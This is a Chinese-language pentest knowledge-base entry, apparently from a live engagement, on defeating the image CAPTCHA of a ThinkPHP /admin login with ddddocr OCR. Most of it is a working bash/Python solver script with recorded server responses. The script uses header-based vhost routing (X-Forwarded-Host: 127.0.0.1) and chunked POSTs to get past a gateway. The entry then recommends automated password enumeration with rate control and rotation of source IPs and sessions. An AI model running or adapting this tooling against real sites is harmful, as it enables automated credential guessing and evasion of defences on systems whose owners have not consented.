# ThinkPHP 后台 /admin 登录图形验证码 → ddddocr 自动识别绕过

## 适用面 / 判据
- 后台登录页 `/admin/Login/index.html` 与验证码接口 `/admin/Login/verify.html` 匿名可达（ThinkPHP 多应用，app\admin 挂 /admin 前缀）。
- 验证码接口返回 `{"data":{"key":"<32hex>","img":"data:image/png;base64,..."},"verify_status":true,"status":200}`，
  **key 与图片同时下发**，前端不额外做绑定校验。
- 图片特征：200x62 调色板 PNG、4 个字母数字字符、单一主色（RGB 三通道恒定）、干扰只有背景彩色杂点、无扭曲/干扰线
  ⇒ 通用 OCR 零训练即可命中（tesseract 全变体失败，ddddocr 直接可用）。
- 判定成立的两级回显（同一 key、同一 PHPSESSID）：
  - `verify` 正确 → HTTP 200 / **51 字节** `{"status":0,"msg":"请检查用户名或者密码"}`（验证码闸门已穿，进入口令校验）
  - `verify` 错误 → HTTP 200 / **36 字节** `{"status":0,"msg":"验证码错误"}`

## 前置条件
1. 请求要落到该后台 vhost。本环境为默认 vhost：**Host 保持真实域名**，加 `X-Forwarded-Host: 127.0.0.1`
   （Host 头选路手法见 kb 条目 id 933）。
2. `curl --http1.1 --tls-max 1.2`：HTTP/2 下改头会被 PROTOCOL_ERROR；TLS1.3 组合可能 alert/EOF。
3. 本机有 HTTP 代理时必须 `--noproxy '*'`（代理按 Host 分流会造成假阴性）。
4. 登录 POST 必须 `Transfer-Encoding: chunked`：前置网关对普通 POST 会在 TLS 层断连（SSL unexpected eof），
   chunked 可稳定拿到回显。
5. 本地装 ddddocr（Pillow/numpy/onnxruntime）。

## 复现脚本（solver.sh）
```bash
#!/usr/bin/env bash
# 用法: ./saaccoin_admin_captcha_ocr_solver.sh https://target.example.com <USER> <PASS>
set -u
T="${1:?target}"; U="${2:-probeuser}"; P="${3:-probePass123}"
J=$(mktemp); PNG=$(mktemp --suffix=.png); BODY=$(mktemp)
C="curl -sS -k --http1.1 --tls-max 1.2"
H=(-H 'X-Forwarded-Host: 127.0.0.1')

# Step1 取验证码（匿名，key+图片同时下发）
$C -c "$J" "${H[@]}" -o "$BODY" -D - "$T/admin/Login/verify.html"
KEY=$(python3 -c 'import json,sys;print(json.load(open(sys.argv[1]))["data"]["key"])' "$BODY")
python3 - "$BODY" "$PNG" <<'PY'
import base64,json,sys
d=json.load(open(sys.argv[1]))
b=d["data"]["img"].split(",",1)[1]
open(sys.argv[2],"wb").write(base64.b64decode(b))
PY
file "$PNG"   # 期望: PNG image data, 200 x 62

# Step2 OCR
CODE=$(python3 - "$PNG" <<'PY'
import sys,ddddocr
ocr=ddddocr.DdddOcr(show_ad=False)
print(ocr.classification(open(sys.argv[1],"rb").read()))
PY
)
echo "key=$KEY code=$CODE"

# Step3 提交（必须 chunked）
echo -n "username=$U&password=$P&verify=$CODE&key=$KEY&rememberMe=true" \
 | $C -b "$J" "${H[@]}" -H 'Content-Type: application/x-www-form-urlencoded' \
       -H 'Transfer-Encoding: chunked' --data-binary @- \
       -X POST "$T/admin//Login/index.html" -w '\nHTTP=%{http_code} SIZE=%{size_download}\n'
# 51B / "请检查用户名或者密码" => 验证码已穿；36B / "验证码错误" => 未过

# Step4 阴性对照：同 key 同会话，只把 verify 改成 zzzz
echo -n "username=$U&password=$P&verify=zzzz&key=$KEY&rememberMe=true" \
 | $C -b "$J" "${H[@]}" -H 'Content-Type: application/x-www-form-urlencoded' \
       -H 'Transfer-Encoding: chunked' --data-binary @- \
       -X POST "$T/admin//Login/index.html" -w '\nHTTP=%{http_code} SIZE=%{size_download}\n'
# 期望 36B / "验证码错误"：证明 Step3 的分支推进由验证码值决定，非会话重置或巧合
```

## 实测回显（2026-11-11，task#159 / finding#585）
```
GET /admin/Login/verify.html  (+X-Forwarded-Host: 127.0.0.1)
  200, Content-Type: application/json; charset=utf-8
  {"data":{"key":"<32hex>","img":"data:image/png;base64,iVBORw0KGgo..."},"verify_status":true,"status":200}
  Set-Cookie: PHPSESSID=...
  PNG: 200x62, 4 字符, 单一主色 + 彩色杂点, 无干扰线
ddddocr(show_ad=False).classification(png) -> "qkux"   (4 位小写字母数字)

POST /admin//Login/index.html  (同 PHPSESSID / 同 key / chunked)
  verify=qkux -> 200 / 51B  {"status":0,"msg":"请检查用户名或者密码"}
  verify=zzzz -> 200 / 36B  {"status":0,"msg":"验证码错误"}   (16s 后, 其余参数完全相同)
```

## 影响与定级
- 验证码是 `/admin` 登录链上唯一剩余的前置自动化防护；它被稳定识别通过 ⇒ 后台账号口令可脚本化做凭据强度验证/凭据复用验证（全自动字典枚举）。
- **注意**：51B 文案只说明"验证码已通过、账号口令错误"，**不是登录成功**。
  未拿到后台会话与管理员数据前不得升级严重度，本条定 medium。
- 继续推进方向：用同一套取码→识别→提交循环做口令枚举（控速、轮换源 IP/会话）；成功后用该会话回读一条仅管理员可见的数据做对账。

## 常见失败原因
1. 忘加 `X-Forwarded-Host: 127.0.0.1`（或 Host 未按目标实际选路口径处理）→ 打到主站鉴权或 404。
2. POST 没走 chunked → `OpenSSL SSL_read: unexpected eof`，误判"接口不可用"。
3. 走了本地 HTTP 代理 → 代理由 Host 分流，回显不是目标后台；加 `--noproxy '*'`。
4. key 与会话不匹配（重新 GET 后仍用旧 key / 丢了 PHPSESSID Cookie）→ 恒定 36B「验证码错误」。
5. ddddocr 返回空串：确认 base64 前缀已剥离、PNG 完整落盘；此图无需二值化/去噪预处理。
6. 用 tesseract 判"不可识别"是错误结论——该字体/噪点组合 tesseract 全变体失败，ddddocr 直接命中。
7. 把 51B 回显当成登录成功去测后台接口 —— 会拿到 401/跳登录页，别误报影响面。
